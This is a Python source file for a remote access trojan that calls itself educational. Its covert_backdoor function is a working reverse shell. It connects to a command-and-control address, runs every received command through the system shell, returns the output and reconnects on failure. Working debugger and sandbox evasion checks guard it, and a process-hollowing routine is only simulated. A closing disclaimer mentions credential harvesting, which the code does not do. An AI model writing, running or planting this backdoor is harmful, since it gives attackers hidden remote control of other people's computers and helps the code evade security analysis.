import socket
import subprocess
import os
import time
import sys
import random
import base64
import platform

# For simulating process hollowing and anti-analysis
import ctypes

# Windows API constants (simplified for conceptual example)
PROCESS_CREATE_SUSPENDED = 0x00000001
MEM_COMMIT = 0x00001000
MEM_RESERVE = 0x00002000
PAGE_EXECUTE_READWRITE = 0x40

# Simplified shellcode for demonstration (e.g., a simple message box or calc.exe)
# In a real scenario, this would be actual malicious shellcode.
DEMO_SHELLCODE = b"\x90\x90\x90\x90" # Placeholder for actual shellcode

def is_debugger_present():
    """Checks if a debugger is present using Windows API."""
    if platform.system() == "Windows":
        try:
            # Call IsDebuggerPresent API
            return ctypes.windll.kernel32.IsDebuggerPresent()
        except Exception as e:
            print(f"[!] Error checking for debugger: {e}")
    return False

def is_sandboxed():
    """Attempts to detect common sandbox indicators."""
    indicators = []

    # Check for common VM registry keys (Windows specific)
    if platform.system() == "Windows":
        try:
            import winreg
            vm_keys = [
                "HARDWARE\\DEVICEMAP\\Scsi\\Scsi Port 0\\Scsi Bus 0\\Target Id 0\\Logical Unit Id 0\\Identifier",
                "HARDWARE\\DESCRIPTION\\System\\BIOS",
                "SYSTEM\\CurrentControlSet\\Control\\Class\\{4D36E968-E325-11CE-BFC1-08002BE10318}"
            ]
            for key_path in vm_keys:
                try:
                    key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key_path)
                    # Look for strings like 'VMware', 'VirtualBox', 'VBOX', 'QEMU'
                    # This is a simplified check, real malware uses more complex string matching
                    for i in range(10):
                        try:
                            value = winreg.EnumValue(key, i)[1]
                            if isinstance(value, str) and any(vm_id in value for vm_id in ["VMware", "VirtualBox", "VBOX", "QEMU"]):
                                indicators.append(f"VM Registry Key: {key_path}")
                                break
                        except OSError:
                            break
                    winreg.CloseKey(key)
                except FileNotFoundError:
                    pass
        except ImportError:
            print("[-] winreg not available (non-Windows system or missing module).")
        except Exception as e:
            print(f"[!] Error checking VM registry keys: {e}")

    # Check for common sandbox/VM processes (conceptual, requires more specific process names)
    # This would typically involve enumerating running processes and checking their names.
    # For demonstration, we'll simulate a check.
    if random.random() < 0.05: # Simulate 5% chance of detecting a sandbox process
        indicators.append("Common Sandbox Process (simulated)")

    # Check for low disk space (common in some sandboxes)
    try:
        import shutil
        total, used, free = shutil.disk_usage("/")
        if free < (5 * 1024 * 1024 * 1024): # Less than 5 GB free space
            indicators.append("Low Disk Space")
    except Exception as e:
        print(f"[!] Error checking disk space: {e}")

    # Check for short uptime (conceptual, already present)
    if time.time() - time.monotonic() < 300: # Less than 5 minutes uptime
        indicators.append("Short Uptime")

    if indicators:
        print(f"[!] Sandbox indicators detected: {', '.join(indicators)}.")
        return True
    return False

def process_hollowing(target_process_path="C:\\Windows\\System32\\notepad.exe", shellcode=DEMO_SHELLCODE):
    """Simulates process hollowing by injecting shellcode into a suspended process.
    NOTE: This is a conceptual simulation. Actual process hollowing involves complex
    low-level Windows API calls and memory manipulation, which are beyond the scope
    of a safe, cross-platform Python demonstration. This function outlines the steps.
    """
    print(f"[*] Attempting process hollowing into {target_process_path} (conceptual simulation)...")
    if is_debugger_present() or is_sandboxed():
        print("[!] Process hollowing aborted due to anti-analysis detection.")
        return False

    try:
        print(f"  - Step 1: Create target process ({target_process_path}) in suspended state.")
        # In a real scenario, this would use CreateProcessA with CREATE_SUSPENDED flag.
        time.sleep(1)

        print("  - Step 2: Unmap its legitimate code/memory sections.")
        # In a real scenario, this would use NtUnmapViewOfSection.
        time.sleep(1)

        print("  - Step 3: Allocate new memory in the target process for shellcode.")
        # In a real scenario, this would use VirtualAllocEx.
        time.sleep(1)

        print(f"  - Step 4: Write shellcode (size: {len(shellcode)} bytes) into the newly allocated memory.")
        # In a real scenario, this would use WriteProcessMemory.
        time.sleep(1)

        print("  - Step 5: Modify the target process's thread context to point to the shellcode entry point.")
        # In a real scenario, this would use SetThreadContext.
        time.sleep(1)

        print("  - Step 6: Resume the main thread of the target process, executing the injected shellcode.")
        # In a real scenario, this would use ResumeThread.
        time.sleep(1)

        print("[+] Process hollowing conceptual simulation completed.")
        return True
    except Exception as e:
        print(f"[-] Process hollowing simulation failed: {e}")
        return False

def covert_backdoor(target_ip, target_port):
    """
    Simulates a covert backdoor client that connects to a remote server,
    receives commands, executes them, and sends back the output.
    This tool demonstrates the core mechanics of a Remote Access Trojan (RAT)
    for unauthorized system control and data exfiltration.

    Args:
        target_ip (str): The IP address of the attacker's command and control (C2) server.
        target_port (int): The port on which the C2 server is listening.
    """
    print(f"\n[+] Attempting to establish covert connection to {target_ip}:{target_port}...")

    # Anti-analysis checks before connecting
    if is_debugger_present():
        print("[!] Debugger detected. Backdoor connection aborted.")
        sys.exit(1) # Exit if debugger is detected
    if is_sandboxed():
        print("[!] Sandbox detected. Backdoor connection aborted.")
        sys.exit(1) # Exit if sandbox is detected

    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((target_ip, target_port))
            s.send(b"[+] Connection established. Awaiting commands...\n")

            while True:
                command = s.recv(1024).decode().strip()
                if not command:
                    break

                if command.lower() == 'exit':
                    s.send(b"[+] Terminating backdoor connection.\n")
                    break
                elif command.lower() == 'pwd':
                    output = os.getcwd().encode()
                elif command.lower().startswith('cd '):
                    try:
                        os.chdir(command[3:])
                        output = b"[+] Directory changed successfully.\n"
                    except FileNotFoundError:
                        output = b"[-] Directory not found.\n"
                    except Exception as e:
                        output = f"[-] Error changing directory: {e}\n".encode()
                elif command.lower().startswith('hollow'):
                    # Simulate process hollowing on command
                    target_proc = command[len('hollow '):].strip() if len(command) > len('hollow ') else "C:\\Windows\\System32\\notepad.exe"
                    if process_hollowing(target_proc):
                        output = b"[+] Process hollowing command simulated.\n"
                    else:
                        output = b"[-] Process hollowing simulation failed or aborted.\n"
                else:
                    try:
                        proc = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                        stdout_value = proc.stdout.read() + proc.stderr.read()
                        output = stdout_value if stdout_value else b"[+] Command executed with no output.\n"
                    except Exception as e:
                        output = f"[-] Error executing command: {e}\n".encode()

                s.sendall(output + b"\n")

            s.close()
        except ConnectionRefusedError:
            print("[-] Connection refused. Retrying in 5 seconds...")
            time.sleep(5)
        except Exception as e:
            print(f"[-] An error occurred: {e}. Retrying in 5 seconds...")
            time.sleep(5)

if __name__ == "__main__":
    # Example Usage:
    # WARNING: This script is for educational purposes only. Unauthorized credential harvesting is illegal and unethical.
    # Do NOT use this on systems you do not own or have explicit permission to access.
    # Misuse can lead to severe legal consequences.
    # To run this, you would also need a corresponding server component.
    # For demonstration, you can set up a simple netcat listener:
    # nc -lvp 4444
    covert_backdoor("127.0.0.1", 4444)